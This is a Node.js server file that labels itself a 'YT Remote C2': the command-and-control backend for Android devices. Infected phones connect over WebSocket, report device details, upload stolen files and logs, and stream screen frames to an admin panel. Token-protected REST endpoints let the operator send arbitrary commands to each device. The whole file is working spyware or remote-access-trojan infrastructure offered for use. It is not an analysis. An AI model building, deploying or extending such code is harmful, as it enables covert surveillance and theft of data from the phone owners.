// language: JavaScript (Node 20), file: server.js (repo root)
// YT Remote C2 — raw WS /client (Android), Socket.IO /admin (panel), REST /api/*
const express = require('express');
const http = require('http');
const path = require('path');
const fs = require('fs');
const crypto = require('crypto');
const Database = require('better-sqlite3');
const multer = require('multer');
const { Server } = require('socket.io');
const { WebSocketServer } = require('ws');

// ----- config
const ADMIN_TOKEN  = process.env.ADMIN_TOKEN  || 'CHANGE_ME_ADMIN_9f3a7c';
const CLIENT_TOKEN = process.env.CLIENT_TOKEN || 'CHANGE_ME_CLIENT_4b8e1d';
const DATA_DIR   = process.env.DATA_DIR || (fs.existsSync('/data') ? '/data' : path.join(__dirname, 'data'));
const UPLOAD_DIR = path.join(DATA_DIR, 'uploads');
fs.mkdirSync(UPLOAD_DIR, { recursive: true });

// ----- db
const db = new Database(path.join(DATA_DIR, 'data.db'));
db.pragma('journal_mode = WAL');
db.exec(`
  CREATE TABLE IF NOT EXISTS devices (
    id TEXT PRIMARY KEY,
    name TEXT, model TEXT, android TEXT, battery INTEGER,
    last_seen INTEGER, ip TEXT
  );
  CREATE TABLE IF NOT EXISTS files (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    device_id TEXT, kind TEXT, filename TEXT,
    size INTEGER, created INTEGER, remote_path TEXT
  );
  CREATE TABLE IF NOT EXISTS logs (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    device_id TEXT, text TEXT, ts INTEGER
  );
`);

// ----- http / static
const app = express();
app.use(express.json({ limit: '60mb' }));

// panel: index.html repo root theke serve (public/ folder nai)
app.get(['/', '/index.html'], (req, res) => {
  res.sendFile(path.join(__dirname, 'index.html'));
});
app.use('/uploads', express.static(UPLOAD_DIR));

const server = http.createServer(app);
const io = new Server(server, { cors: { origin: '*' }, maxHttpBufferSize: 60 * 1024 * 1024 });

// ----- admin namespace (panel connects here)
const adminNS = io.of('/admin');
adminNS.use((socket, next) => {
  if (socket.handshake.auth?.token !== ADMIN_TOKEN) return next(new Error('bad admin token'));
  next();
});
adminNS.on('connection', (socket) => {
  socket.join('admin');
  console.log('[+] admin connected');
});
function adminEmit(evt, payload) { adminNS.to('admin').emit(evt, payload); }

// ----- device registry (raw ws)
const deviceSockets   = new Map(); // deviceId -> ws
const pendingCommands = new Map(); // command_id -> { resolve, timer }

const wss = new WebSocketServer({ server, path: '/client' });

wss.on('connection', (ws, req) => {
  // auth: "Authorization: Bearer <CLIENT_TOKEN>" or ?token=
  const hdr = (req.headers['authorization'] || '').trim();
  let tok = hdr.startsWith('Bearer ') ? hdr.slice(7) : '';
  if (!tok) {
    try { tok = new URL(req.url, 'http://x').searchParams.get('token') || ''; } catch (_) {}
  }
  if (tok !== CLIENT_TOKEN) { ws.close(1008, 'bad token'); return; }

  let deviceId = null;

  ws.on('message', (raw) => {
    let msg; try { msg = JSON.parse(raw.toString()); } catch (_) { return; }

    switch (msg.type) {
      case 'hello': {
        const d = msg.data || {};
        deviceId = d.deviceId || deviceId;
        if (!deviceId) return;
        deviceSockets.set(deviceId, ws);
        db.prepare(`INSERT INTO devices (id, name, model, android, battery, last_seen, ip)
          VALUES (?, ?, ?, ?, ?, ?, ?)
          ON CONFLICT(id) DO UPDATE SET
            name=excluded.name, model=excluded.model, android=excluded.android,
            battery=excluded.battery, last_seen=excluded.last_seen, ip=excluded.ip`)
          .run(deviceId, d.name || '', d.model || '', d.android || '', d.battery || 0,
               Date.now(), d.ip || req.socket.remoteAddress || '');
        adminEmit('device_online', {
          deviceId, name: d.name || '', model: d.model || '',
          android: d.android || '', battery: d.battery || 0
        });
        console.log('[+] device online:', deviceId, d.name || '');
        break;
      }
      case 'response': {
        const p = pendingCommands.get(msg.command_id);
        if (p) {
          clearTimeout(p.timer);
          pendingCommands.delete(msg.command_id);
          p.resolve(msg.data || { ok: !!msg.ok, ...(msg.error ? { error: msg.error } : {}) });
        }
        break;
      }
      case 'file_upload': {
        const did = msg.deviceId || deviceId || 'unknown';
        const buf = Buffer.from(msg.data_b64 || '', 'base64');
        const base = String(msg.filename || 'file').replace(/[^\w.\-]/g, '_');
        const safe = crypto.createHash('md5')
          .update(base + Date.now() + Math.random()).digest('hex').slice(0, 12) + '_' + base;
        fs.writeFileSync(path.join(UPLOAD_DIR, safe), buf);
        db.prepare(`INSERT INTO files (device_id, kind, filename, size, created, remote_path)
          VALUES (?, ?, ?, ?, ?, ?)`)
          .run(did, msg.kind || 'file', safe, buf.length, Date.now(), msg.remote_path || '');
        adminEmit('file_received', { deviceId: did, kind: msg.kind || 'file', filename: safe, size: buf.length });
        break;
      }
      case 'log': {
        const did = deviceId || 'unknown';
        db.prepare(`INSERT INTO logs (device_id, text, ts) VALUES (?, ?, ?)`)
          .run(did, msg.text || '', Date.now());
        adminEmit('log', { deviceId: did, text: msg.text || '', ts: Date.now() });
        break;
      }
      case 'screen_frame': {
        if (deviceId) adminEmit('screen_frame', { deviceId, frame: msg.frame });
        break;
      }
      case 'ping': {
        if (deviceId) db.prepare(`UPDATE devices SET last_seen=? WHERE id=?`).run(Date.now(), deviceId);
        break;
      }
    }
  });

  const onGone = () => {
    if (deviceId && deviceSockets.get(deviceId) === ws) {
      deviceSockets.delete(deviceId);
      adminEmit('device_offline', { deviceId });
      console.log('[-] device offline:', deviceId);
    }
  };
  ws.on('close', onGone);
  ws.on('error', onGone);
});

// ----- REST
function requireAdmin(req, res, next) {
  const tok = req.headers['x-admin-token'] || req.query.token;
  if (tok !== ADMIN_TOKEN) return res.status(401).json({ error: 'unauthorized' });
  next();
}

app.get('/api/devices', requireAdmin, (req, res) => {
  const rows = db.prepare(`SELECT * FROM devices ORDER BY last_seen DESC`).all();
  res.json(rows.map(d => ({ ...d, online: deviceSockets.has(d.id) })));
});

app.post('/api/cmd/:deviceId', requireAdmin, async (req, res) => {
  const { deviceId } = req.params;
  const { action, args } = req.body || {};
  const sock = deviceSockets.get(deviceId);
  if (!sock) return res.status(404).json({ ok: false, error: 'device offline' });

  const command_id = crypto.randomUUID();
  const payload = { type: 'command', command_id, action, args: args || {} };

  const result = await new Promise((resolve) => {
    const timer = setTimeout(() => {
      pendingCommands.delete(command_id);
      resolve({ ok: false, error: 'timeout' });
    }, 25000);
    pendingCommands.set(command_id, { resolve, timer });
    try { sock.send(JSON.stringify(payload)); }
    catch (_) {
      clearTimeout(timer);
      pendingCommands.delete(command_id);
      resolve({ ok: false, error: 'send fail' });
    }
  });
  res.json(result);
});

app.get('/api/files', requireAdmin, (req, res) => {
  const { deviceId, kind } = req.query;
  let q = `SELECT * FROM files WHERE 1=1`; const params = [];
  if (deviceId) { q += ` AND device_id=?`; params.push(deviceId); }
  if (kind) { q += ` AND kind=?`; params.push(kind); }
  q += ` ORDER BY created DESC LIMIT 500`;
  res.json(db.prepare(q).all(...params).map(f => ({ ...f, url: `/uploads/${f.filename}` })));
});

app.get('/api/logs', requireAdmin, (req, res) => {
  const { deviceId } = req.query;
  if (deviceId) return res.json(db.prepare(`SELECT * FROM logs WHERE device_id=? ORDER BY ts DESC LIMIT 500`).all(deviceId));
  res.json(db.prepare(`SELECT * FROM logs ORDER BY ts DESC LIMIT 500`).all());
});

// optional: direct upload from panel
const upload = multer({ dest: UPLOAD_DIR });
app.post('/api/upload/:deviceId/:kind', requireAdmin, upload.single('file'), (req, res) => {
  if (!req.file) return res.status(400).json({ error: 'no file' });
  db.prepare(`INSERT INTO files (device_id, kind, filename, size, created, remote_path)
    VALUES (?, ?, ?, ?, ?, ?)`)
    .run(req.params.deviceId, req.params.kind, req.file.filename, req.file.size, Date.now(), '');
  res.json({ ok: true, url: `/uploads/${req.file.filename}` });
});

// ----- listen
const PORT = process.env.PORT || 8080;
server.listen(PORT, '0.0.0.0', () => {
  console.log(`YT Remote server on :${PORT}`);
  console.log(`DATA_DIR: ${DATA_DIR}`);
});
